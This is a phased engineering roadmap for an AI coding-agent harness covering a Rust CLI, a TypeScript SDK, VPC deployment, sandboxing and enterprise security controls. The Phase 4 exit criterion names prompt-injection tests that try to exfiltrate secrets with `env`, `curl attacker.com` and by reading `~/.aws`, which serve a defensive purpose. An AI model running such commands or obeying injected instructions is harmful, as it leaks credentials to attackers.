# 4Harness — Implementation Roadmap

This roadmap sequences construction so you ship a **blazing-fast single-binary CLI/daemon early**, unlock **TypeScript/MCP extensibility** next, and layer **Customer VPC scale & CISO-grade governance** onto the exact same core without rewrites.

---

## Phase 0: Workspace, Wire Contracts & Core Traits (Weeks 1–2)
**Goal:** Lock in the trait boundaries and zero-drift Rust ↔ TypeScript protocol generation before writing feature code.

* [ ] Initialize dual monorepo (`Cargo.toml` workspace + `pnpm-workspace.yaml`).
* [ ] Build `crates/harness-proto`:
  * Define canonical `SessionEvent` union (append-only event sourcing schema), `TurnStreamEvent` (normalized LLM chunks), and JSON-RPC / HTTP+SSE wire envelopes.
  * Wire automatic TypeScript type & JSON Schema generation into `packages/protocol`.
* [ ] Define the 5 core traits in `crates/harness-core`: `EventStore`, `StreamBus`, `ModelProvider`, `SandboxDriver`, and `PolicyEngine`.
* [ ] Set up CI guardrails: `cargo clippy`, `cargo deny` (license & CVE supply-chain check for enterprise compliance), binary size budget (`<35MB`), and cold-start benchmark (`<10ms`).

**Exit Criterion:** A mock turn replays deterministically in memory in `<1ms` and emits auto-generated TypeScript types cleanly compiled by `tsc`.

---

## Phase 1: Fast Local Engine, Model Gateway & Single-Binary CLI (Weeks 3–6)
**Goal:** Dogfoodable local developer harness (`4harness` single binary) that already feels noticeably faster than Node-based CLIs.

* [ ] **Unified SSE Model Gateway (`harness-providers`):**
  * Direct `reqwest` + `eventsource-stream` adapters for **Anthropic** (including thinking blocks + prompt caching) and **OpenAI Responses API**.
  * Support corporate TLS (`rustls-platform-verifier` + custom CA PEMs) and `HTTPS_PROXY` from Day 1.
* [ ] **Durable Local Persistence (`harness-storage`):**
  * SQLite WAL `EventStore` implementation with automatic session snapshots, resume-after-Ctrl-C, and full-text transcript search (`FTS5`).
* [ ] **Native Fast-Path Tools (`harness-tools`):**
  * Embedded `ignore` + `grep-regex` code search, globbing, exact + fuzzy unified diff `edit_file`, `read_file` with line/byte budgeting, and interactive PTY shell runner.
* [ ] **Local OS Sandboxing (`harness-sandbox`):**
  * macOS Seatbelt (`sandbox-exec` dynamic profile restricting writes to workspace root + temp dirs) and Linux `Landlock` + `bubblewrap`.
* [ ] **CLI & Editor Protocol (`harness-cli` + `harness-server`):**
  * Interactive CLI/TUI + headless `--json` CI mode + **ACP (Agent Client Protocol)** stdio server so editors (VS Code, Zed, T3 Code) can drive the engine immediately.

**Exit Criterion:** Single static `4harness` binary runs end-to-end coding tasks locally on macOS/Linux with `<10ms` startup, crash-resumable SQLite sessions, and OS-enforced workspace write isolation.

---

## Phase 2: TypeScript SDK (`@harness/sdk`) & Native MCP Host (Weeks 7–9)
**Goal:** Unlock the full TypeScript/npm ecosystem and internal customer extensibility without sacrificing the Rust core.

* [x] **Native Rust MCP Host (`harness-mcp`):**
  * MCP `stdio` and `Streamable HTTP` transports, tool discovery, tool namespacing, timeouts, reconnecting, and approval gates.
  * [ ] OAuth 2.1 logins, resources and prompts, and live tool list changes.
* [ ] **`@harness/sdk` (TypeScript):**
  * Author `defineTool` (with `Zod` -> JSON Schema compilation), `defineHook` (`beforeToolCall`, `afterTurn`, `transformContext`), and `defineWorkflow` (deterministic multi-step agent orchestration in TS).
  * Build the **Outbound Worker Transport** (HTTP/2 / WebSocket task-queue multiplexing + local Unix socket auto-spawner for `.harness/*.ts` files on dev laptops).
* [ ] **Client SDK Methods:**
  * Typed TS control-plane client (`client.sessions.create()`, `client.sessions.stream()`, `client.approvals.resolve()`) for building custom web UIs, Slack bots, and CI integrations.

**Exit Criterion:** An external developer installs `@harness/sdk`, defines 3 custom Zod-validated SaaS tools and a lifecycle guardrail in TypeScript, and runs them seamlessly against both local `4harness` CLI and a remote `4harness serve` daemon.

---

## Phase 3: Customer VPC Cluster Runtime & Packaging (Weeks 10–14)
**Goal:** Deploy the exact same binary horizontally inside locked-down enterprise AWS, GCP, Azure, and on-prem Kubernetes VPCs.

* [ ] **Cloud Provider VPC Model Adapters:**
  * Add **AWS Bedrock** (`aws-sigv4` / IRSA), **GCP Vertex AI** (Workload Identity), and **Azure OpenAI** (Entra ID) to `harness-providers` so customer prompts never leave their cloud provider's private backbone.
* [ ] **Cluster State & PubSub (`harness-storage`):**
  * PostgreSQL `EventStore` with optimistic concurrency control (session lease locking) + Redis Streams / NATS `StreamBus` so clients can disconnect/reconnect to any stateless `harnessd` pod mid-stream.
* [ ] **Zero-Socket HITL Approvals:**
  * Webhook / Slack / API approval lifecycle (`ApprovalRequested` -> pod releases memory -> signed `ApprovalResolved` resumes turn on any available replica).
* [ ] **Remote Ephemeral Sandboxes (`harness-sandbox`):**
  * Kubernetes Sandbox Pod driver (`gVisor` / `Kata` `RuntimeClass`, strict egress `NetworkPolicy`, PVC workspace mounts) + Docker daemon driver for single-VM VPC installs.
* [ ] **Enterprise VPC Packaging (`deploy/`):**
  * Multi-stage Docker build producing a `~25MB` `distroless` static image.
  * Production Helm chart supporting air-gapped private container registries, custom CA ConfigMaps, HorizontalPodAutoscaler, and single-VM `docker-compose.yml` fallback.

**Exit Criterion:** A 3-replica `harnessd` deployment inside a private VPC (no public internet access, routing LLMs strictly via private AWS Bedrock VPC endpoints) executes concurrent agent workflows, survives pod kills mid-turn, and resumes paused HITL approvals cleanly.

---

## Phase 4: Enterprise Governance, Policy & Zero-Trust Security (Weeks 15–18)
**Goal:** Pass strict enterprise InfoSec, SOC2, HIPAA, and CISO architectural reviews.

* [ ] **AWS Cedar Policy Engine (`harness-policy`):**
  * Pre-execution policy evaluation over `(Principal, Action, Resource, Context)` for every tool call, MCP server, model selection, and network domain.
  * Policy dry-run / shadow mode for safe enterprise rollouts.
* [ ] **Zero-Trust Egress & Credential Broker (`harness-sandbox`):**
  * Local forward/MITM proxy per sandbox enforcing domain allowlists and injecting short-lived credentials from **HashiCorp Vault / AWS Secrets Manager / OIDC On-Behalf-Of (OBO)** at the HTTP edge—keeping raw secrets completely out of LLM context and sandbox env vars.
* [ ] **Streaming DLP & Secret Redaction (`harness-policy`):**
  * `aho-corasick` + `regex` redaction pipeline scrubbing inbound user prompts and outbound tool `stdout`/files before LLM transmission.
* [ ] **Tamper-Evident Audit & SSO:**
  * OIDC / SAML JWT validation, RBAC tenant isolation, and SHA-256 hash-chained audit events exported to Splunk / Datadog / S3 Object Lock.

**Exit Criterion:** Red-team prompt-injection tests attempting secret exfiltration (`env`, `curl attacker.com`, reading `~/.aws`) fail deterministically at both the Cedar gate and the egress proxy broker, producing signed SIEM audit alerts.

---

## Phase 5: Context Scale, Subagents & Golden Eval Harness (Weeks 19–22)
**Goal:** Handle massive enterprise monorepos, multi-hour autonomous runs, and regression-free upgrades.

* [ ] **Context Compiler & Compaction (`harness-core`):**
  * Token-budgeted context assembly, artifact offloading (large tool outputs saved to workspace/blob store with summaries in context), and hierarchical turn compaction.
  * `tree-sitter` repository map generator in Rust for fast symbol navigation across polyglot enterprise repos.
* [ ] **Scoped Subagent Orchestration:**
  * Parallel subagent spawning with isolated context windows, read-only or git-worktree sandbox isolation, and restricted Cedar capability subsets.
* [ ] **Observability & FinOps:**
  * OpenTelemetry GenAI semantic conventions (traces per session -> turn -> LLM call / tool execution) + per-tenant/team token & dollar budget enforcement.
* [ ] **Golden Trajectory Eval Suite (`evals/`):**
  * Record/replay harness plus benchmark suite measuring task completion, policy compliance, token efficiency, and harness overhead latency in CI.

---

## Key Enterprise VPC Risks & Upfront Mitigations

| Risk | Why It Bites in Enterprise VPCs | Upfront Mitigation |
| :--- | :--- | :--- |
| **Corporate TLS Inspection Proxies (Zscaler, Netskope, Squid)** | Hardcoded Mozilla root bundles in Rust (`webpki-roots`) fail immediately inside corporate networks with custom root CAs. | Use `rustls-platform-verifier` + explicit `HARNESS_CUSTOM_CA_BUNDLE` support in `harness-providers` and `harness-mcp` from Phase 1. |
| **No Nested Virtualization in Customer K8s Nodes** | Firecracker requires `/dev/kvm`, which standard AWS EKS / Azure AKS managed nodes often disable. | Support **Kubernetes Pods with `gVisor` (`runsc`)** or standard hardened containers + Linux `Landlock`/`seccomp` as the default VPC sandbox, with Firecracker/Kata as an opt-in tier. |
| **Rust Core ↔ TS Worker Version Skew** | Platform team upgrades `harnessd` monthly while app teams upgrade `@harness/sdk` quarterly. | Version the wire protocol (`/v1/worker`), enforce additive-only JSON/Protobuf schema evolution in CI, and negotiate capabilities during worker handshake. |
| **Air-Gapped VPC Installs** | Customer VPC blocks `npmjs.org`, `crates.io`, and Docker Hub entirely. | Core ships as 1 static container image; bundle default prompts, Cedar schemas, and `tree-sitter` grammars directly into the Rust binary at compile time. |

---

## 5 Decisions to Confirm Before Scaffolding Phase 0

1. **Wire Protocol between Rust Core & `@harness/sdk`:**
   * *Recommendation:* **HTTP/2 + SSE + JSON-RPC 2.0** (human-debuggable with `curl`, works natively across browser UIs, ACP editors, MCP, and corporate L7 proxies that sometimes drop raw gRPC trailers).
2. **Primary VPC Sandbox Default:**
   * *Recommendation:* **Ephemeral Kubernetes Pods (`gVisor` optional) + Docker fallback** for Phase 3, adding Firecracker microVMs only if running untrusted multi-tenant code on bare metal.
3. **CLI TUI Strategy:**
   * *Recommendation:* Pure Rust **`ratatui`** inside `harness-cli` (keeps the single zero-dependency ~25MB binary promise intact on dev laptops).
4. **License & Open-Core Boundary (if commercial):**
   * Decide early which crates are Apache-2.0/MIT (e.g., `harness-core`, `@harness/sdk`, `harness-cli`) vs. Enterprise-licensed (`harness-policy` Cedar/DLP, SSO/OBO, SIEM audit, VPC cluster HA) so crate boundaries match licensing cleanly.
5. **Project / Binary Name:**
   * Confirm CLI & package naming (`4harness` / `harnessd` / `@harness/sdk` or your product brand name) before initializing `Cargo.toml` and `package.json`.
